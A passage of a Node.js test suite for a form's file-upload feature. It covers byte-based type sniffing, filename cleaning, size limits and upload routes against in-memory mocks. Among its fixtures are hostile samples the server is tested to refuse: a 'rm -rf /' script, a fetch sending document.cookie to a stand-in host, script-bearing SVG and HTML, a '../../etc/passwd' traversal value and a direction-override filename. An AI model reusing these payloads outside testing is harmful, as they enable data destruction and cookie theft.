/* node functions/lib/form-files.test.js — a form's "File upload" field, end to end on the server: what a file is by its
   first bytes (lib/form-files.js sniff), the field in a stored and a public form (lib/forms.js), and the real router
   (lib/api.js handleApi) against an in-memory Firestore and an in-memory bucket:
     POST /api/public/form-file              a visitor's upload — every refusal, the size limit, the honeypot, the limit
     POST /api/register                      the response keeps the reference, the file is kept, a refused one is not
     GET  /api/event/registrations/file      the team's download — signed out, another portal, a Viewer, no section
     GET  /api/event/registrations/export    the CSV: the file's name and a link to that route
     DELETE /api/event/registrations         the response's files go with it
   and the removal of uploads that were never submitted. No network. Exits 1 on failure. */
'use strict';
var fs = require('fs');
var path = require('path');
var EventEmitter = require('events');

var passed = 0, failed = 0;
function check(name, ok, detail) {
  if (ok) { passed++; return; }
  failed++;
  console.error('FAIL ' + name + (detail !== undefined ? ' — ' + (typeof detail === 'string' ? detail : JSON.stringify(detail)) : ''));
}

delete process.env.K_SERVICE;
delete process.env.ACCESS_CONFIG_DOC;
process.env.ALLOWED_EMAIL_DOMAIN = 'timesinternet.in';

/* ---------- files, by their bytes ---------- */
var MB = 1024 * 1024;
function pad(buf, size) { return Buffer.concat([buf, Buffer.alloc(Math.max(0, size - buf.length), 0x20)]); }
var PDF = Buffer.from('%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\ntrailer\n%%EOF\n');
var JPG = Buffer.concat([Buffer.from([0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10]), Buffer.from('JFIF\0 picture bytes')]);
var PNG = Buffer.concat([Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]), Buffer.from('IHDR and the rest')]);
/* a ZIP with these entries, stored (no compression): local headers, the central directory, its end record */
function zip(names) {
  var locals = [], central = [], at = 0;
  names.forEach(function (n) {
    var name = Buffer.from(n, 'utf8'), data = Buffer.from('x');
    var lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034B50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt32LE(data.length, 18); lh.writeUInt32LE(data.length, 22); lh.writeUInt16LE(name.length, 26);
    var ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014B50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt32LE(data.length, 20); ch.writeUInt32LE(data.length, 24); ch.writeUInt16LE(name.length, 28); ch.writeUInt32LE(at, 42);
    locals.push(lh, name, data); central.push(ch, name);
    at += 30 + name.length + data.length;
  });
  var cd = Buffer.concat(central), end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054B50, 0); end.writeUInt16LE(names.length, 8); end.writeUInt16LE(names.length, 10); end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(at, 16);
  return Buffer.concat(locals.concat([cd, end]));
}
var DOCX = zip(['[Content_Types].xml', '_rels/.rels', 'word/document.xml']);
var PPTX = zip(['[Content_Types].xml', '_rels/.rels', 'ppt/presentation.xml', 'ppt/slides/slide1.xml']);
var XLSX = zip(['[Content_Types].xml', '_rels/.rels', 'xl/workbook.xml']);
var DOCM = zip(['[Content_Types].xml', 'word/document.xml', 'word/vbaProject.bin']);
var ZIP = zip(['readme.txt', 'setup.exe']);
var JAR = zip(['META-INF/MANIFEST.MF', 'Main.class']);
/* an OLE container (the older Office files) with a stream of that name in its directory */
var OLE_HEAD = Buffer.from([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
function ole(streams) {
  return Buffer.concat([OLE_HEAD, Buffer.alloc(504), Buffer.from('Root Entry', 'utf16le'), Buffer.alloc(64)].concat(streams.map(function (s) { return Buffer.concat([Buffer.from(s, 'utf16le'), Buffer.alloc(64)]); })));
}
var DOC = ole(['WordDocument', '1Table']), PPT = ole(['PowerPoint Document']), XLS = ole(['Workbook']);
var MSI = ole(['!_StringData', '!_Tables']), DOC_MACRO = ole(['WordDocument', 'Macros', '_VBA_PROJECT']);
var EXE = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(120), Buffer.from('This program cannot be run in DOS mode.')]);
var ELF = Buffer.concat([Buffer.from([0x7F, 0x45, 0x4C, 0x46, 2, 1, 1, 0]), Buffer.alloc(40)]);
var HTML = Buffer.from('<!doctype html><html><body><script>alert(1)</script></body></html>');
var SVG = Buffer.from('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>');
var SVG2 = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
var SCRIPT = Buffer.from('#!/bin/sh\nrm -rf /\n'), JS = Buffer.from('fetch("https://x.example/?c=" + document.cookie);\n');
var GZIP = Buffer.concat([Buffer.from([0x1F, 0x8B, 0x08, 0, 0, 0, 0, 0]), Buffer.alloc(20)]);
var RAR = Buffer.concat([Buffer.from('Rar!\x1A\x07\x00', 'latin1'), Buffer.alloc(20)]);
var SEVENZ = Buffer.concat([Buffer.from([0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C]), Buffer.alloc(20)]);

var forms = require('./forms');
var FF = require('./form-files');

[['pdf', PDF], ['jpg', JPG], ['png', PNG], ['docx', DOCX], ['pptx', PPTX], ['xlsx', XLSX], ['doc', DOC], ['ppt', PPT], ['xls', XLS]].forEach(function (k) {
  check('by its first bytes: ' + k[0], FF.sniff(k[1]) === k[0], String(FF.sniff(k[1])));
});
[['a program (.exe)', EXE], ['a program (ELF)', ELF], ['HTML', HTML], ['SVG', SVG], ['SVG with no XML line', SVG2], ['a shell script', SCRIPT],
  ['JavaScript', JS], ['a ZIP archive', ZIP], ['a Java archive', JAR], ['gzip', GZIP], ['RAR', RAR], ['7z', SEVENZ], ['an installer (OLE, not Office)', MSI],
  ['a Word file with macros (.docm)', DOCM], ['an old Word file with macros', DOC_MACRO], ['nothing', Buffer.alloc(0)], ['plain text', Buffer.from('hello there, this is text')]
].forEach(function (k) {
  check('refused whatever it is called: ' + k[0], FF.sniff(k[1]) === null, String(FF.sniff(k[1])));
});
check('a ZIP that only says it is one (no list at its end) is refused', FF.sniff(Buffer.concat([Buffer.from('PK\x03\x04', 'latin1'), Buffer.alloc(100)])) === null);
check('not a buffer: nothing', FF.sniff('%PDF-1.7') === null && FF.sniff(null) === null);

var DOCS_F = { id: 'doc', type: 'file', label: 'Supporting document', accept: 'documents' };
var PICS_F = { id: 'photo', type: 'file', label: 'Photo', accept: 'pictures' };
var BOTH_F = { id: 'any', type: 'file', label: 'Any', accept: 'both' };
check('a documents field takes documents only', ['pdf', 'doc', 'docx', 'ppt', 'pptx', 'xls', 'xlsx'].every(function (k) { return FF.accepts(DOCS_F, k); }) && !FF.accepts(DOCS_F, 'jpg') && !FF.accepts(DOCS_F, 'png'));
check('a pictures field takes pictures only', FF.accepts(PICS_F, 'jpg') && FF.accepts(PICS_F, 'png') && !FF.accepts(PICS_F, 'pdf') && !FF.accepts(PICS_F, 'docx'));
check('"both" takes both, and nothing takes an unknown kind', Object.keys(FF.KINDS).every(function (k) { return FF.accepts(BOTH_F, k); }) && !FF.accepts(BOTH_F, null) && !FF.accepts(BOTH_F, 'exe') && !FF.accepts(BOTH_F, 'constructor'));
check('a field that does not say takes documents', FF.accepts({ type: 'file' }, 'pdf') && !FF.accepts({ type: 'file' }, 'png'));
check('the limit is 10 MB', FF.MAX_BYTES === 10 * MB && forms.FILE_MAX_BYTES === 10 * MB);

check('the name: its folders and its ending go, the real kind\'s ending comes', FF.cleanName('C:\\Users\\a\\..\\report.final.exe', 'pdf') === 'report.final.pdf', FF.cleanName('C:\\Users\\a\\..\\report.final.exe', 'pdf'));
check('the name: no control or direction-changing characters', FF.cleanName('inv\u202Efdp.exe\r\n', 'docx') === 'inv fdp.docx', FF.cleanName('inv\u202Efdp.exe\r\n', 'docx'));
check('the name: nothing left is "file"', FF.cleanName('', 'png') === 'file.png' && FF.cleanName('.htaccess', 'pdf') === 'htaccess.pdf' && FF.cleanName('///', 'jpg') === 'file.jpg');
check('the name: at most 100 characters and its ending', FF.cleanName(new Array(400).join('a') + '.pdf', 'pdf').length === 104);
check('a size in words', FF.sizeLabel(1.5 * MB) === '1.5 MB' && FF.sizeLabel(2 * MB) === '2 MB' && FF.sizeLabel(2048) === '2 KB' && FF.sizeLabel(12) === '12 bytes');

/* ---------- reading the upload: never more than the limit is held ---------- */
(function () {
  var req = new EventEmitter(), got = [], resumed = 0;
  req.resume = function () { resumed++; };
  FF.readCapped(req, 10, function (err, buf) { got.push([err, buf]); });
  req.emit('data', Buffer.alloc(6));
  check('under the limit: nothing answered yet', got.length === 0);
  req.emit('data', Buffer.alloc(5));
  check('one byte over the limit: refused at once, with nothing handed on', got.length === 1 && got[0][0] === 'too-large' && !got[0][1], JSON.stringify(got));
  req.emit('data', Buffer.alloc(1000)); req.emit('end');
  check('what arrives after that is let go by, and the answer is given once', got.length === 1 && resumed === 1);
  var req2 = new EventEmitter(), got2 = [];
  FF.readCapped(req2, 10, function (err, buf) { got2.push([err, buf]); });
  req2.emit('data', Buffer.from('12345')); req2.emit('data', Buffer.from('67890')); req2.emit('end');
  check('exactly the limit: the whole body', got2.length === 1 && got2[0][0] === null && got2[0][1].toString() === '1234567890');
  var req3 = new EventEmitter(), got3 = [];
  FF.readCapped(req3, 10, function (err) { got3.push(err); });
  req3.emit('data', Buffer.from('123')); req3.emit('aborted'); req3.emit('end');
  check('a connection that broke: failed, once', got3.length === 1 && got3[0] === 'failed');
  var got4 = [];
  FF.readCapped({ rawBody: Buffer.alloc(11) }, 10, function (err, buf) { got4.push([err, buf]); });
  check('a body the platform already read: the same limit', got4[0][0] === 'too-large' && !got4[0][1]);
})();

/* ---------- the field, in a form ---------- */
check('"File upload" is a field type, named so', forms.FIELD_TYPES.indexOf('file') !== -1 && forms.FIELD_TYPE_LABELS.file === 'File upload');
check('the builder is offered it as a blank field, taking documents', (function () {
  var p = forms.FIELD_PRESETS.filter(function (x) { return x.presetId === 'blank-file'; })[0];
  return !!p && p.label === 'File upload' && p.field.type === 'file' && p.field.accept === 'documents';
})());
check('the three choices, documents first and the default', JSON.stringify(forms.FILE_ACCEPTS) === '["documents","pictures","both"]' && forms.FILE_ACCEPT_DEFAULT === 'documents' &&
  forms.FILE_ACCEPT_LABELS.documents === 'Documents: PDF, Word, PowerPoint, Excel' && forms.FILE_ACCEPT_LABELS.pictures === 'Pictures: JPG, PNG' && forms.FILE_ACCEPT_LABELS.both === 'Documents and pictures');
check('what the visitor reads under the field', forms.FILE_HINTS.documents === 'PDF, Word, PowerPoint or Excel, up to 10 MB' && /up to 10 MB$/.test(forms.FILE_HINTS.pictures) && /up to 10 MB$/.test(forms.FILE_HINTS.both));
function formWith(extra) {
  return { name: 'Nomination', fields: [{ id: 'email', type: 'email', label: 'Email', required: true }].concat(extra), submitLabel: 'Send', successMessage: 'Thanks.' };
}
var made = forms.cleanFormInput(formWith([{ type: 'file', label: 'Supporting document', required: true }, { type: 'file', label: 'Photo', accept: 'pictures' }, { type: 'file', label: 'Either', accept: 'both' }]), { creating: true });
check('a form with File upload fields is stored: an id from the label, documents unless it says', !made.error && made.value.fields[1].id === 'supporting_document' && made.value.fields[1].accept === 'documents' && made.value.fields[1].required === true &&
  made.value.fields[2].accept === 'pictures' && made.value.fields[3].accept === 'both', JSON.stringify(made));
check('no other setting is stored on it', JSON.stringify(Object.keys(made.value.fields[1]).sort()) === '["accept","help","id","label","placeholder","required","type"]', Object.keys(made.value.fields[1]).join());
check('an unknown choice is refused, naming the field', (function () { var r = forms.cleanFormInput(formWith([{ type: 'file', label: 'Doc', accept: 'anything' }]), { creating: true }); return !!r.error && r.field === 'fields.1.accept'; })());
check('only a File upload field has the choice', (function () { var r = forms.cleanFormInput(formWith([{ type: 'text', label: 'Doc', accept: 'documents' }]), { creating: true }); return !!r.error && r.field === 'fields.1.accept'; })());
check('a size or a count is not a setting', !!forms.cleanFormInput(formWith([{ type: 'file', label: 'Doc', maxSize: 50 }]), { creating: true }).error && !!forms.cleanFormInput(formWith([{ type: 'file', label: 'Doc', multiple: true }]), { creating: true }).error);
check('it cannot take the place of one of the registration\'s own columns', !!forms.cleanFormInput(formWith([{ id: 'company', type: 'file', label: 'Company' }]), { creating: true }).error);
var storedF = forms.storedForm('nominate', { name: 'N', fields: [{ id: 'email', type: 'email', label: 'E', required: true }, { id: 'doc', type: 'file', label: 'Doc' }, { id: 'pic', type: 'file', label: 'Pic', accept: 'pictures' }, { id: 't', type: 'text', label: 'T', accept: 'pictures' }] });
check('read back: the choice, documents when it was never stored, and never on another type', storedF.fields[1].accept === 'documents' && storedF.fields[2].accept === 'pictures' && !('accept' in storedF.fields[3]));
var pubF = forms.publicForm(storedF, { settings: {} }, null);
check('a visitor\'s page is told the type and the choice', pubF.fields[1].type === 'file' && pubF.fields[1].accept === 'documents' && pubF.fields[2].accept === 'pictures' && !('accept' in pubF.fields[3]));
var TOKEN = 'a'.repeat(32);
check('an answer is the reference the upload gave', JSON.stringify(forms.cleanAnswer(DOCS_F, { file: TOKEN, name: 'x.pdf', size: 5 })) === JSON.stringify({ value: { file: TOKEN } }) && JSON.stringify(forms.cleanAnswer(DOCS_F, TOKEN)) === JSON.stringify({ value: { file: TOKEN } }));
check('no answer is empty', forms.cleanAnswer(DOCS_F, undefined).empty === true && forms.cleanAnswer(DOCS_F, '').empty === true && forms.cleanAnswer(DOCS_F, {}).empty === true && forms.cleanAnswer(DOCS_F, { file: '' }).empty === true);
check('anything else is not a reference: attach it again', ['../../etc/passwd', 'A'.repeat(32), TOKEN + '0', 'https://evil.example/x.pdf', 7, ['x']].every(function (v) {
  return forms.cleanAnswer(DOCS_F, v).error === 'Please attach the file for Supporting document again.' || (typeof v !== 'string' && !!forms.cleanAnswer(DOCS_F, { file: v }).error);
}));
var readA = forms.validateAnswers({ fields: forms.withConsent([{ id: 'email', type: 'email', label: 'E', required: true }, Object.assign({ required: true }, DOCS_F), PICS_F]) }, { answers: { email: 'a@b.in', doc: { file: TOKEN, name: 'evil<script>', size: 99999999999, kind: 'exe' } }, consent: true });
check('a response\'s files are listed for the route, and nothing the page says about one is believed', Object.keys(readA.errors).length === 0 && JSON.stringify(readA.files) === JSON.stringify([{ field: 'doc', token: TOKEN }]) && JSON.stringify(readA.answers.doc) === JSON.stringify({ file: TOKEN }) && !('photo' in readA.answers));
var readB = forms.validateAnswers({ fields: forms.withConsent([{ id: 'email', type: 'email', label: 'E', required: true }, Object.assign({ required: true }, DOCS_F)]) }, { answers: { email: 'a@b.in' }, consent: true });
check('a required file that is not there', readB.errors.doc === 'Please attach a file for Supporting document.' && readB.files.length === 0, JSON.stringify(readB.errors));
check('a form with no File upload field lists none', forms.validateAnswers({ fields: forms.withConsent(forms.defaultFields()) }, { answers: {}, consent: true }).files.length === 0);

/* ---------- the page says the server's sentences ---------- */
var RV = fs.readFileSync(path.join(__dirname, '../../templates/_shared/rv-forms.js'), 'utf8');
function q(s) { return '\'' + s.replace(/\\/g, '\\\\').replace(/'/g, '\\\'') + '\''; }
['documents', 'pictures', 'both'].forEach(function (a) {
  check('the page: the same hint and the same "wrong kind" for ' + a, RV.indexOf(q(forms.FILE_HINTS[a])) !== -1 && RV.indexOf(q(forms.FILE_WRONG_KIND[a])) !== -1);
});
check('the page: the same too large, empty and failed', RV.indexOf(q(forms.FILE_TOO_LARGE)) !== -1 && RV.indexOf(q(forms.FILE_EMPTY)) !== -1 && RV.indexOf(q(forms.FILE_UPLOAD_FAILED)) !== -1);
check('the page: the same limit, the same reference, the same route', /var FILE_MAX_BYTES = 10 \* 1024 \* 1024;/.test(RV) && RV.indexOf('var FILE_TOKEN_RE = ' + String(forms.FILE_TOKEN_RE) + ';') !== -1 && /var FILE_URL = '\/api\/public\/form-file';/.test(RV));
check('the page: the endings it lets through are the kinds the server knows', (function () {
  var m = /var FILE_EXTS = \{ documents: \[([^\]]*)\], pictures: \[([^\]]*)\] \};/.exec(RV);
  if (!m) return false;
  var docs = m[1].replace(/['\s]/g, '').split(','), pics = m[2].replace(/['\s]/g, '').split(',');
  var want = function (g) { return Object.keys(FF.KINDS).filter(function (k) { return FF.KINDS[k].group === g; }); };
  return JSON.stringify(docs.slice().sort()) === JSON.stringify(want('documents').sort()) && JSON.stringify(pics.filter(function (x) { return x !== 'jpeg'; }).sort()) === JSON.stringify(want('pictures').sort());
})());

/* ---------- an in-memory Firestore (documents by path) and an in-memory bucket ---------- */
var admin = require('firebase-admin');
var DOCS = {}, seq = 0;
function clone(v) { return v == null ? v : JSON.parse(JSON.stringify(v)); }
function isIncrement(v) { return !!v && typeof v === 'object' && v.constructor && /Increment/.test(v.constructor.name); }
function isDelete(v) { return !!v && typeof v === 'object' && v.constructor && /Delete/.test(v.constructor.name); }
function segments(key) {
  if (key && typeof key === 'object' && Array.isArray(key.segments)) return key.segments.slice();
  if (key && typeof key === 'object' && typeof key.formattedName === 'string') return key.formattedName.split('.');
  return String(key).split('.');
}
function put(obj, segs, value) {
  var o = obj;
  for (var i = 0; i < segs.length - 1; i++) { if (!o[segs[i]] || typeof o[segs[i]] !== 'object') o[segs[i]] = {}; o = o[segs[i]]; }
  var k = segs[segs.length - 1];
  if (isIncrement(value)) o[k] = (Number(o[k]) || 0) + Number(value.operand);
  else if (isDelete(value)) delete o[k];
  else if (value && typeof value === 'object' && !Array.isArray(value)) { if (!o[k] || typeof o[k] !== 'object') o[k] = {}; Object.keys(value).forEach(function (x) { put(o[k], [x], value[x]); }); }
  else o[k] = clone(value);
}
function apply(p, op, args) {
  if (op === 'delete') { delete DOCS[p]; return; }
  if (op === 'update' && !DOCS[p]) throw new Error('NOT_FOUND: ' + p);
  if (op === 'set' && !(args[1] && args[1].merge)) DOCS[p] = {};
  if (!DOCS[p]) DOCS[p] = {};
  if (op === 'update' && args.length > 1 && (typeof args[0] !== 'object' || Array.isArray(args[0].segments) || typeof args[0].formattedName === 'string')) {
    for (var i = 0; i < args.length; i += 2) put(DOCS[p], segments(args[i]), args[i + 1]);
    return;
  }
  var data = args[0] || {};
  Object.keys(data).forEach(function (k) { put(DOCS[p], op === 'update' ? k.split('.') : [k], data[k]); });
}
function snapOf(p) {
  var d = DOCS[p], data = d ? clone(d) : undefined;
  return { id: p.split('/').pop(), exists: !!d, ref: docRef(p), data: function () { return data === undefined ? undefined : clone(data); },
    get: function (f) { var v = data; String(f).split('.').forEach(function (s) { v = v == null ? undefined : v[s]; }); return v; } };
}
function docRef(p) {
  return { id: p.split('/').pop(), path: p,
    collection: function (n) { return colRef(p + '/' + n); },
    get: function () { return Promise.resolve(snapOf(p)); },
    set: function (data, o) { apply(p, 'set', [data, o]); return Promise.resolve(); },
    update: function () { try { apply(p, 'update', [].slice.call(arguments)); return Promise.resolve(); } catch (e) { return Promise.reject(e); } },
    delete: function () { apply(p, 'delete'); return Promise.resolve(); } };
}
function colRef(p, qy) {
  qy = qy || { filters: [], lim: 0, order: null, after: null };
  function next(change) { return colRef(p, Object.assign({}, qy, change)); }
  function rows() {
    var list = Object.keys(DOCS).filter(function (k) { return k.indexOf(p + '/') === 0 && k.slice(p.length + 1).indexOf('/') === -1; }).sort()
      .filter(function (k) { return qy.filters.every(function (w) { return w[1] === '==' && DOCS[k][w[0]] === w[2]; }); })
      .filter(function (k) { return !qy.order || DOCS[k][qy.order.f] !== undefined; })
      .map(function (k) { return snapOf(k); });
    if (qy.order) list.sort(function (a, b) { var x = a.data()[qy.order.f], y = b.data()[qy.order.f]; return (x < y ? -1 : x > y ? 1 : 0) * (qy.order.desc ? -1 : 1); });
    if (qy.after) { var at = list.map(function (s) { return s.id; }).indexOf(qy.after.id); list = list.slice(at + 1); }
    if (qy.lim) list = list.slice(0, qy.lim);
    return list;
  }
  return { path: p,
    doc: function (id) { return docRef(p + '/' + (id || ('auto' + String(++seq).padStart(12, '0')))); },
    add: function (data) { var r = docRef(p + '/auto' + String(++seq).padStart(12, '0')); apply(r.path, 'set', [data]); return Promise.resolve(r); },
    where: function (f, op, v) { return next({ filters: qy.filters.concat([[f, op, v]]) }); },
    select: function () { return next({}); },
    orderBy: function (f, dir) { return next({ order: { f: f, desc: dir === 'desc' } }); },
    startAfter: function (snap) { return next({ after: snap }); },
    limit: function (n) { return next({ lim: n }); },
    count: function () { return { get: function () { var n = rows().length; return Promise.resolve({ data: function () { return { count: n }; } }); } }; },
    get: function () { var list = rows(); return Promise.resolve({ docs: list, size: list.length, empty: !list.length }); } };
}
function txOf(queued) {
  var tx = {
    get: function (x) { return x.get(); },
    set: function (ref, data, o) { queued.push([ref.path, 'set', [data, o]]); return tx; },
    update: function (ref) { queued.push([ref.path, 'update', [].slice.call(arguments, 1)]); return tx; },
    create: function (ref, data) { queued.push([ref.path, 'set', [data]]); return tx; },
    delete: function (ref) { queued.push([ref.path, 'delete', []]); return tx; }
  };
  return tx;
}
/* the bucket: objects by name, each { buffer, metadata }; every call is noted, so "never made public" can be checked */
var OBJECTS = {}, BUCKET_CALLS = [];
function gone(name) { var e = new Error('No such object: ' + name); e.code = 404; return e; }
function fileOf(name) {
  return { name: name, get metadata() { return OBJECTS[name] ? OBJECTS[name].metadata : {}; },
    save: function (buf, opts) {
      BUCKET_CALLS.push(['save', name]);
      var m = (opts && opts.metadata) || {};
      OBJECTS[name] = { buffer: Buffer.from(buf), metadata: { contentType: m.contentType, cacheControl: m.cacheControl, contentDisposition: m.contentDisposition, size: String(buf.length), timeCreated: new Date().toISOString(), metadata: Object.assign({}, m.metadata) } };
      return Promise.resolve();
    },
    getMetadata: function () { BUCKET_CALLS.push(['getMetadata', name]); return OBJECTS[name] ? Promise.resolve([clone(OBJECTS[name].metadata)]) : Promise.reject(gone(name)); },
    copy: function (dest) {
      BUCKET_CALLS.push(['copy', name, dest.name]);
      if (!OBJECTS[name]) return Promise.reject(gone(name));
      OBJECTS[dest.name] = { buffer: Buffer.from(OBJECTS[name].buffer), metadata: clone(OBJECTS[name].metadata) };
      return Promise.resolve([dest]);
    },
    download: function () { BUCKET_CALLS.push(['download', name]); return OBJECTS[name] ? Promise.resolve([Buffer.from(OBJECTS[name].buffer)]) : Promise.reject(gone(name)); },
    delete: function () { BUCKET_CALLS.push(['delete', name]); if (!OBJECTS[name]) return Promise.reject(gone(name)); delete OBJECTS[name]; return Promise.resolve(); },
    exists: function () { return Promise.resolve([!!OBJECTS[name]]); },
    makePublic: function () { BUCKET_CALLS.push(['makePublic', name]); return Promise.resolve(); },
    getSignedUrl: function () { BUCKET_CALLS.push(['getSignedUrl', name]); return Promise.resolve(['https://signed.example/' + name]); } };
}
var FB = {
  db: {
    collection: function (n) { return colRef(n); },
    getAll: function () { var a = [].slice.call(arguments).filter(function (r) { return r && r.path; }); return Promise.resolve(a.map(function (r) { return snapOf(r.path); })); },
    runTransaction: function (fn) {
      var queued = [];
      return Promise.resolve().then(function () { return fn(txOf(queued)); }).then(function (out) { queued.forEach(function (w) { apply(w[0], w[1], w[2]); }); return out; });
    },
    batch: function () {
      var queued = [], tx = txOf(queued);
      tx.commit = function () { queued.forEach(function (w) { apply(w[0], w[1], w[2]); }); return Promise.resolve(); };
      return tx;
    }
  },
  bucket: {
    name: 'test-bucket',
    file: fileOf,
    getFiles: function (opts) {
      BUCKET_CALLS.push(['getFiles', opts && opts.prefix]);
      var names = Object.keys(OBJECTS).filter(function (n) { return n.indexOf((opts && opts.prefix) || '') === 0; }).sort();
      /* as the real bucket: the next page starts after a name, so removing what a page listed skips nothing */
      if (opts && opts.pageToken) names = names.filter(function (n) { return n > opts.pageToken; });
      var size = (opts && opts.maxResults) || 1000, page = names.slice(0, size);
      return Promise.resolve([page.map(fileOf), names.length > size ? { pageToken: page[page.length - 1] } : null]);
    }
  },
  auth: { verifyIdToken: function (t) { return Promise.resolve({ email: t + '@timesinternet.in', uid: 'u-' + t, email_verified: true, firebase: { sign_in_provider: 'google.com' } }); } }
};
var FIREBASE = require.resolve('./firebase');
require.cache[FIREBASE] = { id: FIREBASE, filename: FIREBASE, loaded: true, children: [], paths: [], exports: { getFirebase: function () { return FB; } } };
var etEvents = require('./et-events');
etEvents.listIpEvents = function () { return Promise.resolve([]); };
etEvents.listAwards = function () { return Promise.resolve([]); };
global.fetch = function () { return Promise.resolve({ ok: false, status: 404, text: function () { return Promise.resolve(''); }, json: function () { return Promise.resolve({}); } }); };

var api = require('./api');

/* one request through the router. opts: who (a signed-in person, by Bearer token; null: signed out), cookie (the
   app's sign-in cookie instead), ip, body (a Buffer: the raw body), headers */
var ipN = 0;
function call(method, url, opts) {
  opts = opts || {};
  return new Promise(function (resolve) {
    var h = Object.assign({ host: 'cms.example', 'x-forwarded-for': opts.ip || ('10.0.' + Math.floor(++ipN / 250) + '.' + (ipN % 250)) }, opts.headers || {});
    if (opts.who) h.authorization = 'Bearer ' + opts.who;
    if (opts.cookie) h.cookie = '__session=' + opts.cookie;
    var raw = opts.body === undefined ? Buffer.alloc(0) : Buffer.isBuffer(opts.body) ? opts.body : Buffer.from(JSON.stringify(opts.body));
    if (opts.body !== undefined && !Buffer.isBuffer(opts.body)) h['content-type'] = 'application/json';
    if (Buffer.isBuffer(opts.body)) { h['content-type'] = 'application/octet-stream'; if (!h['content-length']) h['content-length'] = String(raw.length); }
    var req = { method: method, url: url, headers: h, socket: { remoteAddress: '127.0.0.1' }, rawBody: raw };
    req.on = function () { return req; }; req.resume = function () {};
    var res = { statusCode: 200, headers: {}, headersSent: false,
      setHeader: function (k, v) { res.headers[k.toLowerCase()] = v; }, getHeader: function (k) { return res.headers[k.toLowerCase()]; },
      writeHead: function (s, hh) { res.statusCode = s; Object.keys(hh || {}).forEach(function (k) { res.headers[k.toLowerCase()] = hh[k]; }); res.headersSent = true; return res; },
      write: function () { return true; },
      end: function (b) {
        var buf = b == null ? Buffer.alloc(0) : Buffer.isBuffer(b) ? b : Buffer.from(String(b)), j = null;
        try { j = JSON.parse(buf.toString('utf8')); } catch (e) { /* not JSON */ }
        resolve({ status: res.statusCode, json: j, text: buf.toString('utf8'), buffer: buf, headers: res.headers });
      } };
    api.handleApi(req, res);
  });
}
function wait(ms) { return new Promise(function (r) { setTimeout(r, ms || 20); }); }

var T0 = '2026-10-01T00:00:00.000Z';
function seedEvent(id, data) {
  DOCS['events/' + id] = Object.assign({ name: 'CIO Awards 2027', createdAt: T0, updatedAt: T0, status: 'live', published: true, portal: 'cio', counters: { audienceV: 2 } }, data || {});
}
function seedForm(eventId, id, fields, data) {
  DOCS['events/' + eventId + '/forms/' + id] = Object.assign({ name: 'Nomination', title: 'Nominate', purpose: 'nomination', fields: fields, submitLabel: 'Send', successMessage: 'Thank you.',
    countsAsRegistration: false, needsApproval: false, open: true, duplicates: 'reject', order: 1, template: 'blank', rev: 1, createdAt: T0, updatedAt: T0 }, data || {});
}
var FIELDS = [
  { id: 'email', type: 'email', label: 'Official email', required: true },
  { id: 'entry_title', type: 'text', label: 'Entry title', required: false },
  { id: 'supporting_document', type: 'file', label: 'Supporting document', required: true, accept: 'documents' },
  { id: 'photo', type: 'file', label: 'Photo', required: false, accept: 'pictures' },
  { id: 'anything', type: 'file', label: 'Anything', required: false, accept: 'both' }
];
seedEvent('awards');
seedForm('awards', 'nominate', FIELDS);
seedForm('awards', 'closed-form', FIELDS, { open: false });
seedEvent('draft-ev', { published: false, status: 'draft' });
seedForm('draft-ev', 'nominate', FIELDS);
seedEvent('shut-ev', { settings: { registration: { open: false } } });
seedForm('shut-ev', 'nominate', FIELDS);
seedEvent('hr-ev', { portal: 'hr' });
seedForm('hr-ev', 'nominate', FIELDS);
/* who is who (Settings › Access): maker is a company account at the default role (Editor, every portal) */
DOCS['config/access'] = { defaultRole: 'editor', members: {
  'viewer@timesinternet.in': { role: 'viewer', portals: ['*'] },
  'hronly@timesinternet.in': { role: 'editor', portals: ['hr'] },
  'nosection@timesinternet.in': { role: 'editor', portals: ['*'], sections: ['content'] },
  'speakersonly@timesinternet.in': { role: 'editor', portals: ['*'], products: ['speakers'] },
  'booksonly@timesinternet.in': { role: 'books', portals: [], sections: [], products: [], books: 'designer' },
  'blocked@timesinternet.in': { role: 'blocked' }
} };

function up(q, body, opts) {
  var qs = Object.keys(q).map(function (k) { return k + '=' + encodeURIComponent(q[k]); }).join('&');
  return call('POST', '/api/public/form-file?' + qs, Object.assign({ body: body }, opts || {}));
}
var BASE = { eventId: 'awards', formId: 'nominate', fieldId: 'supporting_document', name: 'case-study.pdf', website: '' };
function objectsUnder(prefix) { return Object.keys(OBJECTS).filter(function (n) { return n.indexOf(prefix) === 0; }); }

(async function () {
  /* ---------- the upload ---------- */
  var r = await up(BASE, PDF);
  var tok = r.json && r.json.file && r.json.file.token;
  check('a PDF is taken, signed out', r.status === 200 && r.json.ok === true && forms.FILE_TOKEN_RE.test(tok) && r.json.file.name === 'case-study.pdf' && r.json.file.size === PDF.length && r.json.file.kind === 'pdf', JSON.stringify(r.json));
  var tmpName = 'events/awards/form-uploads-tmp/nominate/supporting_document/' + tok;
  check('stored under the event\'s folder, as a temporary, under a random name', !!OBJECTS[tmpName] && OBJECTS[tmpName].buffer.equals(PDF) && tmpName.indexOf('case-study') === -1 && FF.tmpPath('awards', 'nominate', 'supporting_document', tok) === tmpName, Object.keys(OBJECTS).join());
  check('with what it is (by its bytes), marked temporary, and never to be shown in a page', OBJECTS[tmpName].metadata.contentType === 'application/pdf' && OBJECTS[tmpName].metadata.contentDisposition === 'attachment' && /private/.test(OBJECTS[tmpName].metadata.cacheControl) &&
    OBJECTS[tmpName].metadata.metadata.temporary === '1' && OBJECTS[tmpName].metadata.metadata.kind === 'pdf' && OBJECTS[tmpName].metadata.metadata.name === 'case-study.pdf', JSON.stringify(OBJECTS[tmpName].metadata));
